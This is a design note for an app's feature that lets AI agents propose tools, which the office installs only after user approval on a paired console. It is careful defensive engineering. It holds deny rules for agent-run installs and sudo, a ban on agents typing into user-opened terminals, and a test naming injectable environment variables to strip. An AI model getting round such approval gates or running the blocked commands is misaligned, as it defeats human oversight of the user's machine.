# Design note 09 — Tools for scripts: agents propose tools, the office installs them with your approval (S2–S5)

*Niklaus Wirth (Tech lead), 2026-12-25. Input: `09-scripts-and-tools.md` (requirements, ASVS L2, SEC-OPT-1…6), S1 as
merged in PR #86 (`dcd55b82`), the user's decisions of 2026-12-25, and the code on `main` at `dcd55b82`. No code was
changed. This note is for the security architect to review before anyone builds S4.*

*Revised 2026-12-25 (second pass) to the user's decisions on proposal 9 and Q-S1, and to the criteria in
`09-threat-model.md` (SC-1 to SC-43). The Q-S1 build plan is in `qs1-design-note.md`.*

## 0.0 Decisions of 2026-12-25, applied in this note

| # | Decision | Where it lands |
| --- | --- | --- |
| Q-S1 | **(b) + (a):** approvals need a console key that only a paired console holds, and agent tools refuse the office's own address | `qs1-design-note.md`, slices QS1-A to QS1-E. **S4b doesn't merge before QS1-C is on `main`.** `tool-proposals/:id/approve\|decline` and `DELETE /api/tools/declines/:tool` carry `@NeedsConsoleKey()` from S4a-4 onwards |
| PF-1 | **A:** catalogue sources only, signed or pinned | §7 |
| S4c scope | **`.dmg` and `.msi` in v1, no `.deb`** | §2.1, §2.3, §7, S4c |
| Q-W1 | **Windows: winget first, then `.msi`** (confirmed). Windows ARM is still open (§11) | §2.1 |
| Q-S2 | **polkit where there is a desktop session**, and **agents can't type into terminal tabs the user opened** (SC-24) | §4, new slice S2c |
| Q-S3 | **S5 blocks only global installs** (`npm i -g`, `pnpm add -g`, `yarn global add`, `pip install --user`, `pip install --break-system-packages`, `pipx install`, `sudo pip`). A plain `pip install` is not blocked | §3, S5 |
| Q-V1 | **Version drift is accepted, but a changed tap or source is refused:** the office re-checks the tap and formula name just before it installs | §2.2, §5, S4b |
| Q-N1 | **winget packages not on Cubo's list become *you run it*** | §2.2, S4a-2 |
| Q-N2 | **`sudo` is blocked by a separate built-in limit the user can switch off**, from the paired console only | §3, S5 |
| Threat model | SC-10 to SC-43 are added to the slices. Programs run only from fixed system paths (SC-20, SC-21), with an allowlisted environment (SC-27) | §2, §8 |
| Decision record | **0008 is Q-S1** (`0008-console-pairing-for-approvals.md`), because it lands first. **This feature's record is 0009** (`0009-office-runs-approved-installs.md`). Proposal 6's is 0010. Check the numbers at merge time | S4b-0 |

## 0. What changed since the requirements, and why

The requirements assumed the office installs nothing: the agent runs the approved command in its own shell (BR-1,
FR-C6). The user decided on 2026-12-25 that **Cubo checks and installs tools in the system itself**, always with their
approval, and shows versions. This note follows that decision. It overrides these parts of the requirements:

| Requirement | Becomes |
| --- | --- |
| BR-1 "the office runs no install command" | The office runs **one install, built from a closed set of templates, after a click in the console**. It still runs no script and has no scripting language |
| FR-C6, `tools_installed` | Dropped. The office installs, checks the version and tells the agent the result |
| FR-C8 (task closed → copy the command) | The tool belongs to the machine, so the install still runs. Only the message to the agent is skipped |
| SEC-OPT-6 | Decided: **B**. The office reads versions with a fixed `--version` probe, plus the manager's own record |
| SEC-OPT-3 | Easier: the office runs every approved install, so the S5 limit denies the agent-run installs it recognises. It never has to let one through once |
| SEC-OPT-4 | Widened by the user: the OS package manager first, then the OS's own package file. In v1 that means `.dmg` and `.msi`; `.deb` is out |

**Why this still fits CLAUDE.md's "no office scripting language".** That rule forbids a language or a runner for
*agents' deterministic work*. This feature has neither. Agents still write and run their scripts with their own tools.
The office runs a fixed list of programs (`brew`, `apt-get`, `winget`, `msiexec`, `hdiutil`, `pkexec`…). It builds their
arguments from validated ids and never passes agent text into them. It runs them only after your click, and never
through a shell. The office already does the same kind of thing elsewhere: `AppCommands` runs an app's commands, and
`NodeProcesses` runs `ps` and PowerShell. I record this as decision 0009 (task S4b-0; 0008 is Q-S1).

**Why the office installs, not the agent's shell** (the brief asked to justify this either way):

| | The office installs (chosen) | The agent runs the approved command |
| --- | --- | --- |
| Is what you approved what runs? | Yes. The office runs the argv it stored, byte for byte | No. The agent can change it, add `&&`, or get the quoting wrong |
| Works the same on every ACP harness | Yes | Depends on each harness's terminal and permission flow |
| Stops installs nobody approved | Approvals never reach the agent, so S5 can deny every agent-run install | S5 has to let one exact command through once. That needs state and is open to races |
| Admin rights | Only through the OS's own consent dialog (UAC, polkit, the macOS Installer), shown to you | A `sudo` password typed into an agent's terminal (SEC-OPT-2 C), or nothing |
| Version check and log | Done by the office; the log can be trusted | Taken on the agent's word (`tools_installed`) |
| Cost | A new port, three OS adapters and a step back from BR-1 | Cheaper, but its security depends on instructions |

## 1. Architecture

```
console ──HTTP (token)──► tools.controller ─┐
agent ──MCP──► ToolProposalTools ───────────┼─► ToolProposalsService ──► ToolProposalsRepository (per floor JSON)
                                             │        │
TaskRunner (opening turn) ─► ToolsService ◄──┘        ├─► Installer (port) ◄── MacInstaller | DebianInstaller |
                               │                      │                        WindowsInstaller | NoInstaller
                               ├─► ToolFinder (port) ◄── PathToolFinder
                               └─► ToolVersions (port) ◄── ProgramToolVersions
Installer adapters ─► ProgramRunner (port) ◄── NodeProgramRunner   (execFile, no shell, timeout, output cap)
                   ─► Downloads (port)     ◄── HttpsDownloads      (S4c only)
```

- **Domain:** `ToolCatalogue`, `LookAlikes`, `InstallPlan`, `ToolProposal` (with its state machine) and
  `PackageIds` (the id pattern for each manager), all under `domain/models`. The services are `ToolsService` (what is
  installed, the prompt block) and `ToolProposalsService` (propose, decide, install, expire).
- **Ports:** `ToolFinder`, `ToolVersions`, `Installer`, `ProgramRunner` and `Downloads`. Installer adapters reach
  programs and the network only through the `ProgramRunner` and `Downloads` ports, which are injected. That is the seam
  that keeps every test away from real package managers.
- **Composition root:** the `Installer` provider picks the adapter from `process.platform` and `/etc/os-release`. Tests
  never take this path: they construct adapters by hand with fakes.
- **No instructions budget used.** `Instructions.ts` stays as it is (31 characters to spare). Agents learn about tools
  from two places: the **Tools for scripts block**, added on the opening turn next to the kept scripts
  (`TaskRunner.ts:972`, the way `KeptScriptsService.open` works), and the `tools_propose` description.

## 2. How "search for the best way" works

### 2.1 Which managers each OS probes

**Managers and system programs are never looked up on the `PATH`** (SC-20, SC-21). Each one is
accepted only at a fixed system location, checked **without running it** (`SystemPrograms`, a domain model holding
the table):

- `brew` only at `/opt/homebrew/bin/brew`, `/usr/local/bin/brew` or `/home/linuxbrew/.linuxbrew/bin/brew`;
- `pkexec`, `apt-get`, `apt-cache` and `dpkg-query` only under `/usr/bin`;
- `hdiutil`, `codesign`, `spctl` and `pkgutil` only under `/usr/bin` or `/usr/sbin`;
- `msiexec`, `reg` and `powershell` only under `%SystemRoot%\System32`;
- `winget` only as the WindowsApps `winget.exe` of the current user.

A program found anywhere else (a task folder, `CUBO_HOME`, `node_modules/.bin`) means "can't install here". `ToolFinder`
still searches the `PATH`, but only to answer "is the **tool** installed" (S2a).

| OS (how detected) | 1st: package manager | 2nd: OS package file | Elevation |
| --- | --- | --- | --- |
| macOS (`darwin`) | `brew` | `.dmg` from a catalogue source (S4c) | brew: never. `.dmg` with an app: copied to `~/Applications`, no admin, quarantine kept. `.dmg` with a `.pkg`: opened in the system Installer, which asks for admin and shows the signer itself (SC-30) |
| Debian/Ubuntu (`/etc/os-release` `ID` or `ID_LIKE` contains `debian` or `ubuntu`) | `apt-get` / `apt-cache` | **None in v1** (no `.deb`) | Always root. Through `/usr/bin/pkexec` (the polkit dialog) when a desktop session exists (Q-S2). With no session: **you run it yourself** |
| Windows (`win32`), **confirmed by the user (Q-W1)** | `winget` (source `winget` only) | `.msi` from a catalogue source | `--scope user` when the package offers it; otherwise Windows shows UAC itself. Per-user MSI when the package supports it, else `msiexec` under UAC (SC-30) |
| Other Linux, or unknown | none in v1 (open question Q-D1) | none | The proposal lists the package ids and says it can't install here (AC-C3) |

### 2.2 How the package id is resolved

`Installer.resolve(request)` returns an `InstallPlan`, or a refusal with a reason. Steps, in order:

1. **A catalogue tool** (`ToolCatalogue`, shipped with Cubo). Its id for each manager and its package-file source come
   from the catalogue, and any id the agent gives that differs is refused (SR-2). The office then asks the manager to
   **confirm** the id and its candidate version, with a read-only query by exact id:
   - brew: `brew info --json=v2 --formula <id>`. The plan needs `tap == "homebrew/core"`; it reads `versions.stable`.
   - apt: `apt-cache policy <id>`. It reads `Candidate:`, and the origin of the candidate must be the distribution's
     own archive. Its `o=` **and** `l=` must equal the distribution, **and** the candidate's site must be one of the
     distribution's archive hosts or the mirror set in the system's sources (SC-22). A PPA or third-party repo is
     refused (SR-5).
   - winget: `winget show --id <id> --exact --source winget --accept-source-agreements --disable-interactivity`. It
     reads `Version`, `Publisher` and the installer scopes on offer. For a catalogue tool, a Publisher other than the
     catalogue's pinned publisher is refused with "publisher changed" (SC-12).
   - When the manager is there and has the package → a **manager plan**. When the manager is missing, or doesn't
     have the package → a **package-file plan** if the catalogue has a source for this OS (S4c), otherwise "can't
     install here" with the reason.
2. **A tool not on the catalogue.** The `tool` name must match `^[a-z0-9][a-z0-9+._-]{0,39}$` (SC-10). The agent may
   give an id for each manager. If it gives none, the office uses the tool name. The id must match that manager's
   pattern (SR-1). The office runs the same exact-id query.
   - Found → a manager plan marked **⚠ Not on Cubo's list**, with the manager's metadata shown in a separate "The
     package manager says" box: homepage, publisher (winget), origin (apt), tap (brew). The look-alike check (SC-11)
     compares the tool name **and** each package id with every catalogue name **and** every catalogue package id. It
     does this after lower-casing and folding `-`, `_` and `.`, and flags a Damerau–Levenshtein distance ≤ 2.
   - **winget, not on the catalogue → elevation `you-run-it`** (Q-N1). The card shows the command to copy, and labels
     the publisher "declared by the package, not verified" (SC-13).
   - Not found → refused. The refusal lists up to 5 near names from the manager's own search (`brew search`,
     `apt-cache search --names-only`, `winget search --source winget`), so the agent can propose again with an exact
     id. **Fuzzy matches are never shown to you as something to approve.**
   - A tool not on the catalogue never gets a package-file plan in v1 (option PF-1 below).
3. **Pinning.** apt pins the candidate (`jq=1.7.1-3`) and winget pins `--version`, so what installs is what you saw.
   brew installs the current stable, which can move between approval and install. **Version drift is accepted
   (Q-V1).** Just before the install, the office runs `brew info --json=v2 --formula <id>` again, and refuses with
   "the package's source changed, review it again" if the tap is no longer `homebrew/core`, or if the formula was
   renamed, migrated or moved to a cask. After installing, the office shows the version it actually found (§5).

The probes run with `ProgramRunner`:

- the fixed system path from `SystemPrograms`, an argv array, no shell;
- a 20 s timeout (`PROBE_TIMEOUT_MS`) and stdout capped at 1 MB;
- an environment built from an **allowlist** (SC-27): `PATH` set to the fixed system folders, `HOME`/`USERPROFILE`,
  `LANG=C`, and the manager's own non-interactive switches (`HOMEBREW_NO_AUTO_UPDATE=1`,
  `DEBIAN_FRONTEND=noninteractive`). Nothing else from the office's environment is passed on: no `DYLD_*`, `LD_*`,
  `NODE_OPTIONS`, `BASH_ENV`, other `HOMEBREW_*`, proxies or `*_CA_*`.

Their output is parsed as data and never shown raw. A version string must match `^[0-9A-Za-z.+~:_-]{1,40}$`, or it
is shown as "unknown" (SC-19).

### 2.3 The plan you approve

```ts
// packages/contract/src/kernel/ToolsForScripts.ts
export const INSTALL_METHODS = ['brew', 'apt', 'winget', 'dmg', 'msi'] as const; // no 'deb' in v1
export type InstallMethod = (typeof INSTALL_METHODS)[number];
export type InstallElevation = 'none' | 'os-prompt' | 'you-run-it';
export type InstallPlanView = {
  readonly method: InstallMethod;
  readonly command: string;            // what will run, shown exactly (argv joined, each part quoted for display)
  readonly packageId: string;
  readonly version: string;            // the candidate version the manager reported, or the release version
  readonly source: string;             // "homebrew/core", "Ubuntu noble main", "winget", "https://github.com/jqlang/jq/releases/…"
  readonly publisher?: string;         // winget Publisher; signer identity for a package file
  readonly sha256?: string;            // package file only
  readonly scope: 'user' | 'machine';
  readonly elevation: InstallElevation;
  readonly known: boolean;             // on Cubo's catalogue
  readonly looksLike?: string;         // catalogue name or id within distance 2 after folding (SC-11)
  readonly publisherVerified: boolean; // true only for a catalogue-pinned publisher or signer (SC-13)
  readonly digest: string;             // SHA-256 of the stored plan; Approve must send it back (SC-17)
};
```

The approval card shows all of it. The command line is first, then version, source, publisher, scope and elevation,
then *Known to Cubo* or *⚠ Not on Cubo's list: check it yourself* and *Looks like jq*. The agent's `why`, `instead` and
`evidence` come under the label **"The agent says"**. The manager's metadata comes under **"The package manager
says"**. Both boxes render plain text only (SC-14):

- no markdown and no live links;
- bidirectional-control and zero-width characters removed;
- Cubo's own badges are never drawn inside them (SC-15).

The other OSes' plans are folded underneath (FR-C3). The labels say "the package manager", never a product name. The
command itself is data and is shown verbatim. For a *you run it* plan, the card says, in EN and pt-PT, to run the
command in your own terminal, not in an office terminal tab, and to check that the pasted line matches the one shown
before pressing Enter (SC-25).

The plan is stored with the proposal. **Approve runs that stored argv**: nothing is resolved again and nothing is
rebuilt from agent input. Approve:

- sends the plan's `digest`; a different stored digest is refused with "the plan changed, review it again";
- is refused once the proposal is no longer `pending`, so only one install is ever queued (SC-17);
- needs the console key (Q-S1, `qs1-design-note.md` §3).

A second task that "joins" a pending proposal with different ids is refused, and the stored plan never changes
(SC-16).

## 3. How unapproved installs are stopped

1. **There is no approve path for an agent.** `tools_propose` can only create a `pending` proposal. The only way to
   approve is `POST /api/tool-proposals/:id/approve` from a **paired** console, with the file token **and** the
   console key (Q-S1). No MCP tool, ACP permission answer, run mode,
   autonomy dial, *Always allow* rule, floor director answer or agent message touches that state (SR-6). Each of these
   has a test that shows the proposal stays `pending` (AC-S4).
2. **The office runs the install**, so the agent never holds an approved command and has nothing to replay
   (AB-9 is gone).
3. **S5, two built-in limits**, in the same list as the existing security rules (`SECURITY_RULES`, matched by
   `RuleMatching` before any dial).
   - **"Install tools through a proposal"** denies, with "Propose the tool first (tools_propose)":
     - the manager installs: `brew install|reinstall|tap`, `apt install`, `apt-get install`, `dpkg -i`,
       `winget install`, `msiexec /i`, `installer -pkg`, `hdiutil attach`, `pkexec`;
     - **only the global** language installs (Q-S3): `npm i|install -g`, `pnpm add -g`, `yarn global add`,
       `pip install --user`, `pip install --break-system-packages`, `pipx install`, `sudo pip`.

     A plain `npm install` or `pip install` (a project or virtual environment) is allowed (SC-41). This limit can't
     be switched off from inside a task.
   - **"No sudo"** (Q-N2) is a **separate** limit that denies `sudo`, `su`, `doas` and `runas`. It is on by default.
     The user can switch it off in Rules, which is a `rules.update` and so needs the paired console (SC-43). The Docs
     say why it exists, and what switching it off allows (for example `sudo docker` on Linux).
4. **Q-S1 is decided: (b) + (a).** Approvals need a console key that only a paired console holds, and agent tools
   refuse the office's own address. Built in `qs1-design-note.md`, slices QS1-A to QS1-E. **S4b doesn't merge
   before QS1-C is on `main`.** An elevated install also needs the OS consent dialog.

## 4. sudo and admin prompts

- The office **never runs `sudo`, `su`, `doas` or `runas`**. It never asks for a password, receives one or stores one.
  It never starts an elevated shell. Nothing in the agent's terminal is involved (SR-8).
- Elevation only happens through **the OS's own consent dialog, shown to you**:
  - Linux uses `/usr/bin/pkexec` (polkit), never one found on the `PATH` (SC-20). The office uses it only when that file
    exists and a graphical session exists (`DISPLAY` or `WAYLAND_DISPLAY`) (Q-S2, decided). If you cancel the dialog, the result is `cancelled`, not `failed`.
  - Windows shows UAC, started by winget or msiexec themselves.
  - macOS shows the Installer's own authentication, for a `.pkg`.
- When no consent dialog is possible (headless Linux, no `pkexec`), the plan's elevation is **`you-run-it`**:
  - The card shows the command (`sudo apt-get install --yes --no-install-recommends -- jq=1.7.1-3`) with *Copy
    command* in place of *Approve install* (AC-C2).
  - After you run it, *Check again* re-reads the `PATH` and the version, and the proposal moves to `installed`.
- `scope` and `elevation` are on the card before you approve: "Installs for you only", or "Installs for every user —
  Windows will ask for administrator permission".
- **Q-S2, decided:** polkit where there is a desktop session; *you run it* only without one. **Agents can type only
  into terminal tabs they opened** (SC-24, slice S2c), and *Copy command* says to use your own terminal (SC-25).

## 5. The version check after install

`ToolProposalsService.install` runs this after the installer exits with 0:

1. `ToolFinder.find([command])`: the command is on the `PATH` now. On Windows the PATH a running process sees doesn't
   refresh, so the office reads the registry `Path` through `ProgramRunner` (`reg query`) as well.
2. **The manager's record:** `brew list --versions <id>`, `dpkg-query -W -f='${Version}' <id>`,
   `winget list --id <id> --exact --source winget`.
3. **The tool's own word**, for catalogue tools: `ToolVersions.version(entry)`. It runs the entry's fixed `versionArgs`
   (for example `["--version"]`) with no shell and a 2 s timeout (`VERSION_TIMEOUT_MS`), and parses the output with the
   entry's `versionPattern`.
4. The proposal becomes `installed`, with the version from step 3 if there is one, else step 2: "Installed jq 1.7.1".
   If that differs from the approved plan's version, the card says so ("approved 1.7.1, installed 1.7.2").
5. The tool snapshot refreshes (FR-B3). New tasks list the tool, and the proposing task gets one message
   (`TasksService.send`): "jq 1.7.1 is installed; use it." The message holds only the validated tool name and a
   version that matched SC-19's pattern. Proposal text (`why`, `instead`, `evidence`) never reaches another task's
   prompt, the director's prompt or the Tools for scripts block (SC-18).

The same `ToolVersions` probe fills the versions in the Tools for scripts list (S2), at office start and on *Check
again*. It never runs at the start of every task.

## 6. Failure paths

| Where | What happens | You see / the agent hears |
| --- | --- | --- |
| `tools_propose` input invalid (pattern, length, separators, URL, unknown manager) | Refused, nothing stored, refusal logged with its reason | Agent: "Not proposed: package: …" |
| Declined on this floor / 2 proposals already in this task / tool already installed | Refused | Agent: "The user declined jq on this floor" / "At most 2 tool proposals per task" / "jq 1.7.1 is installed" |
| Same tool already pending on the floor | Joins it (both tasks named) | One card, "proposed by Ada and Alan" |
| Manager missing, no package-file source | Proposal stored as `cannot-install`, with the reason and the package ids | Card: "The package manager isn't installed here" (AC-C11). Agent: carry on with `instead` |
| Manager probe times out or fails to parse | Same as above, reason "couldn't ask the package manager" | Card offers *Try again* |
| apt candidate from a non-official origin, brew tap not core, winget source not `winget` | Refused (SR-5) | Agent: "Not proposed: jq comes from a third-party source" |
| Another install is running | Queued. **One install at a time per machine** (package managers lock) | "Waiting for another install" |
| Approval not started within 24 h or task closed while queued (`APPROVAL_TTL_MS`) | `expired` | Card: "Approval expired" with *Approve again* |
| You cancel the OS consent dialog | `cancelled` | Card: "You cancelled the administrator prompt" with *Approve again* |
| Installer exits non-zero, or exceeds `INSTALL_TIMEOUT_MS` (15 min, then killed) | `failed`, with the last 500 characters of output, scrubbed of the home path, the user name and anything matching a secret sign. **That output goes to the card only** (SC-26) | Card: "Install failed: No available formula". Agent: a fixed text with the status and the proposal id, never the installer's output. It carries on with `instead` (AC-C6) |
| brew tap or formula changed since the plan (Q-V1) | Refused just before the install, nothing runs | Card: "The package's source changed, review it again" |
| Approve with a stale plan digest, or a second Approve | Refused (SC-17) | Card: "The plan changed, review it again" |
| Approve from a console that isn't paired | 403, nothing changes (Q-S1, SC-1) | The console asks you to open Cubo from the tray or the link, then click again |
| Exit 0 but the command isn't found | `failed`, "installed but not found on the PATH" | Card suggests opening a new terminal (Windows) or *Check again* |
| Package file: download fails, too large (`MAX_PACKAGE_BYTES`), redirect to a host not allowed, checksum or signature mismatch | `failed`; the file is deleted; nothing is executed | Card names the check that failed. Logged with the URL and the expected and actual hash |
| The office stops mid-install | On start, `installing` proposals become `failed` with "the office stopped during the install" | *Check again* finds out whether it got in |
| The task is gone when the install finishes | Install result kept; no message sent | Card as usual |

## 7. The package-file fallback: the trust boundary

The fallback downloads an installer from the internet and runs it. **This is the riskiest part of the feature**, so it
ships last (S4c), and only after the security architect signs off on the S4c PR itself. **v1 has `.dmg` (macOS) and
`.msi` (Windows) only. `.deb` is out.**

**Allowed sources (PF-1 = A, decided).** Only a **catalogue entry** can carry a package-file source. Each source is
pinned in the catalogue, and any change to a pin or key is reviewed by a second maintainer in its PR:

```ts
type PackageFileSource = {
  readonly os: 'darwin' | 'win32';
  readonly kind: 'dmg' | 'msi';
  readonly releases: { readonly host: 'github.com'; readonly repo: string }; // the project's own repository, e.g. jqlang/jq
  readonly asset: string;                         // a pattern with {version} and {arch}
  readonly assetHosts: readonly string[];         // the release-asset hosts redirects may reach (SC-36)
  readonly integrity:
    | { readonly kind: 'signature'; readonly signer: string }     // macOS Team ID / Windows Authenticode subject
    | { readonly kind: 'pinned'; readonly sha256ByVersion: Readonly<Record<string, string>> };
};
```

- The version comes from the release API of that repository (`/repos/{repo}/releases/latest`), over HTTPS. It must
  match `^[0-9A-Za-z.+-]{1,64}$` before it goes into an asset name or a URL (SC-35).
- Downloads use **HTTPS only**. Every redirect hop must be HTTPS, with a host on the source's allowlist (`github.com`,
  `api.github.com`, `assetHosts`). Any other hop stops the download and nothing is kept (SC-36). The size is capped
  (`MAX_PACKAGE_BYTES`, 500 MB).
- **Downloads are limited** (SC-34): one at a time on the machine; at most 3 before approval per floor per day
  (`MAX_PREAPPROVAL_DOWNLOADS`); `CUBO_HOME/installs` capped at `MAX_INSTALLS_BYTES`. Beyond that, the plan waits for a
  click on *Check package*.
- The file goes into an office-owned folder under `CUBO_HOME/installs/<proposal>/`. **It is never written into a task
  folder.**
- **Integrity before approval:** the office downloads and verifies **before** it shows *Approve install*, so the
  card can say "signed by …, SHA-256 …".
- **Same bytes checked and handed on** (SC-32): the file is opened once, never written again by the office, and
  re-hashed just before hand-off. A changed hash → `failed`, the file deleted, nothing run. For anything
  elevated, the program that reads the file as root must check its identity itself, inside the consent step (SC-30):
  - on macOS, the system Installer app opened on the `.pkg` (it checks and shows the signer);
  - on Windows, `msiexec` under UAC (UAC shows the verified publisher);
  - the office never runs `installer -pkg`, or `msiexec` with an elevated token it got another way.

  The card names the signer the OS dialog must show, and says, in EN and pt-PT: "If the system dialog shows any other
  publisher, or none, cancel" (SC-31).

**Integrity checks, per kind:**

- `.dmg`:
  - `hdiutil verify`, then `hdiutil attach -readonly -nobrowse -mountpoint <tmp>`. It is not browsed and not opened
    automatically.
  - An `.app` inside: `codesign --verify --deep --strict` and `spctl --assess --type execute`. The Team ID must equal
    the catalogue `signer`. It is copied from the read-only mount to `~/Applications`, and keeps the quarantine
    attribute, so the OS checks it again at first launch (SC-37).
  - A `.pkg` inside: `pkgutil --check-signature` and `spctl --assess --type install`, with the same Team ID check. It
    is then opened in the system Installer, never run with `installer` (SC-30).
  - The image is detached on every path, including a timeout and an exception (SC-37).
- `.msi`: `Get-AuthenticodeSignature` must give `Valid`, and its subject must equal the catalogue `signer`. Per-user
  MSI when the package supports it; machine scope only under UAC.
- **A checksum file downloaded from the same release, unsigned, is not enough on its own.** It proves the download
  wasn't corrupted. It doesn't prove who made the file.

**Look-alike names.** These two apply on both paths: package-file sources are catalogue-only, and SR-3's edit-distance
check runs on the tool name and on the package id. Specific to package files:

- the repository owner must equal the catalogue's, exactly;
- an asset whose name differs from the pattern is refused.

**What the approval screen must show for a package file:**

- the exact URL;
- the release version and its publish date;
- the SHA-256;
- "Signed by <signer> ✓", or which check passed;
- the file size;
- what will run ("open in the system Installer"; "copy the app to your Applications folder"; `msiexec /i …`);
- the signer the OS dialog must show (SC-31);
- scope and elevation;
- *Known to Cubo*.

**PF-1 is decided: A** (catalogue sources only, signature or pinned checksum required). B and C are dropped. A
version with no pin and no signature gets no fallback ("can't install here"), never an unpinned one.

## 8. Slices, in order

Every slice is a PR off a fresh branch from `origin/main`, and must:

- be built test-first, with AAA tests, at 100% coverage;
- pass the gates: `npm run lint`, `npm run typecheck`, `npm run test:coverage` (clean output) and `npm run build`;
- have every text in EN and pt-PT;
- update the Docs question "How do agents use scripts and tools?" (`DocsEn.ts`, `DocsPt.ts`, `DocsCatalogue.ts`),
  and re-record the Scripts tab video when the screen changes.

**No test spawns a package manager, a version probe or a download.** Each adapter test injects a fake `ProgramRunner` or
`Downloads` and asserts the exact argv.

The only real-process test is `NodeProgramRunner`'s own, and it runs `process.execPath -e "…"`, never a manager.

### S2a — Catalogue, detection, versions, the prompt block (core-api + contract) · medium

- **Files:**
  - `contract/src/kernel/ToolsForScripts.ts`: the constants (`MAX_TOOL_PROPOSALS = 2`,
    `APPROVAL_TTL_MS = 24 * 60 * 60 * 1000`, `MAX_TOOL_WHY = 300`, `MAX_TOOL_INSTEAD = 200`,
    `MAX_TOOL_EVIDENCE = 500`, `MAX_TOOL_DETAIL = 500`, `VERSION_TIMEOUT_MS = 2000`) and the types `ToolStatus`
    and `ToolsSnapshot`.
  - `contract/src/contract/OfficeSnapshot.ts`: adds `tools`.
  - `core-api/src/domain/models/ToolCatalogue.ts`: the entries. Each has a name, the command per OS, `versionArgs`,
    `versionPattern` and the package id per manager.
  - `domain/ports/ToolFinder.ts`, `domain/ports/ToolVersions.ts`, `domain/ports/ProgramRunner.ts`.
  - `domain/models/SystemPrograms.ts`: the fixed system path of each manager and helper (§2.1, SC-20, SC-21), and
    `ProgramEnvironment.ts`: the allowlisted environment (SC-27).
  - `adapters/path-tool-finder/PathToolFinder.ts`: `PATH`/`PATHEXT` rules; `env`, `platform` and an `isFile`
    probe injected.
  - `adapters/program-tool-versions/ProgramToolVersions.ts`.
  - `adapters/node-program-runner/NodeProgramRunner.ts`: `execFile`, `shell: false`, `windowsHide`, timeout,
    output cap, minimal env.
  - `domain/services/tools-service/ToolsService.ts`: `check()`, `snapshot()`, `open(task)` for the prompt block.
  - `TaskRunner.ts:972`: adds `await this.tools.open(task)` after `scripts`.
  - `app/office-loading/OfficeLoading.ts`: starts `check()` after the office starts, without awaiting it.
  - Providers in `app/providers/adapters.providers.ts` and `people.providers.ts`.
- **Interfaces:**

  ```ts
  abstract class ToolFinder { abstract find(commands: readonly string[]): Promise<ReadonlyMap<string, ToolPresence>> }
  type ToolPresence = 'found' | 'missing' | 'unreadable';
  abstract class ProgramRunner {
    abstract run(program: string, args: readonly string[], options: { timeoutMs: number; maxBytes: number; env?: Readonly<Record<string,string>> }):
      Promise<Result<{ stdout: string; stderr: string; code: number }, ProgramFailure>>;
  }
  abstract class ToolVersions { abstract version(entry: CatalogueTool): Promise<string | undefined> }
  ```
- **Tests:**
  - `PathToolFinder.unit.test.ts`: AC-B1 (fake PATH holding `node` and `jq` → both found, `pandoc` missing); AC-B2
    (win32, `PATHEXT=.EXE;.CMD`, `jq.exe`); AC-B5 (unreadable entry → `unreadable`, the others still found);
    macOS also looks in `/opt/homebrew/bin`.
  - `ProgramToolVersions.unit.test.ts`: argv is `["--version"]`; the timeout is `VERSION_TIMEOUT_MS`; the output
    `jq-1.7.1` gives `1.7.1`; a timeout gives `undefined`.
  - `ToolsService.unit.test.ts`: the prompt block lists installed with versions, missing, and declined (declines are
    empty until S4a); there is no path, user name or env value in it (FR-B6, AC-B3); a type with `mayRun: false`
    gets `''` (AC-A2); the block is at most 40 lines (NFR-4).
  - `TaskRunner.unit.test.ts`: the opening turn holds the block after the kept scripts.
  - `ToolCatalogue.unit.test.ts`: every entry's ids match its manager's pattern.
  - `SystemPrograms.unit.test.ts`: a fake `pkexec` first on the `PATH` → `/usr/bin/pkexec` is still the one chosen;
    `brew` only in a task folder → "can't install here" (SC-20, SC-21).
  - `ProgramEnvironment.unit.test.ts`: `DYLD_INSERT_LIBRARIES`, `LD_PRELOAD`, `NODE_OPTIONS`, `BASH_ENV`,
    `HOMEBREW_GITHUB_API_TOKEN`, `HTTPS_PROXY` and `NODE_EXTRA_CA_CERTS` in the office's environment → none is passed
    on (SC-27).
- **Done when:** AC-B1, B2, B3, B5 pass on a fake `PATH` for all three OSes, and the office still starts when the check
  fails.
- **Catalogue ids** are confirmed by the engineer against each manager **by hand, outside tests**, and listed in the
  PR. Known to need care:
  - `yq`: apt's `yq` is a different program from brew's `yq`. That is a look-alike in itself; leave it off apt.
  - `magick` (brew `imagemagick`).
  - `rg` (`ripgrep`, winget `BurntSushi.ripgrep.MSVC`).
  - `sqlite3` (brew `sqlite`).

### S2b — Scripts & tools tab, Tools for scripts view, Check again (console + controller) · medium · after S2a

- **Files:**
  - `core-api/src/communication/controllers/tools/tools.controller.ts`: `GET /api/tools` and
    `POST /api/tools/check`.
  - `console/src/ui/pages/rules/ScriptsTab.tsx`: renamed tab, three views.
  - New `ToolsView.tsx` and `ToolRow.tsx`.
  - `i18n/en.ts` and `pt.ts`.
  - The review page tab: "Scripts & tools" (the user's default).
- **Tests:**
  - `ToolsView.test.tsx`: lists installed ✓ with version, missing, and could-not-check; *Check again* calls the
    endpoint and re-renders (AC-B4); pt-PT labels (AC-B6); buttons have accessible names (NFR-3).
  - The controller unit test checks the token guard as for the other controllers.
- **Done when:** AC-B4 and B6 pass, and the smoke check shows the *Scripts & tools* tab.

### S2c — Agents type only into terminal tabs they opened (core-api) · small · parallel with S2b, can start now

Q-S2 is decided, and SC-24 applies to every floor today, not only to installs.

- **Files:**
  - `domain/services/floor-terminals/FloorTerminals.ts`: each tab records who opened it, `'user'` (the
    `terminals.open` command) or the task id (`terminal_open`).
  - `communication/tools/terminal-tools/…`: `terminal_run`, `terminal_send_keys` and `terminal_read` on a tab the user
    opened → refused with "That tab is the user's; open your own with terminal_open." `terminal_list` shows the tabs,
    marked as the user's.
  - The Docs question on terminals (EN and pt-PT).
- **Tests:**
  - a user-opened tab plus `terminal_run` → refused, and nothing is written to the pty;
  - a tab the task opened → works;
  - a tab another task opened → the current rule kept (the engineer records which rule that is in the PR);
  - a user tab plus `terminal_send_keys` on autopilot with a standing allow-all rule → still refused.
- **Done when:** SC-24 passes. **Open for the user:** should `terminal_read` of a user tab also be refused? I refuse it
  by default, because a user tab may show secrets.

### S3 — Script card in the task room (console) · small · parallel with S2b

- **Files:**
  - a `ScriptProposalCard.tsx` in the task room conversation. It reuses `KeptScriptCard` parts, and its decisions go
    through the existing `scripts.controller.ts` endpoints.
- **Tests:**
  - AC-A5: the card shows name, description, `saves`, `uses`, *Show code* and both *Keep* buttons.
  - AC-A6: keep in the room → the card says "Kept for this floor" and Rules → Proposals no longer lists it.
- **Done when:** AC-A5 and A6 pass. A decision in one place shows in all three.

### S4a — `tools_propose`, resolution, the card and the three choices (no install yet) · large → split into the four parts below

- **S4a-1 Models**:
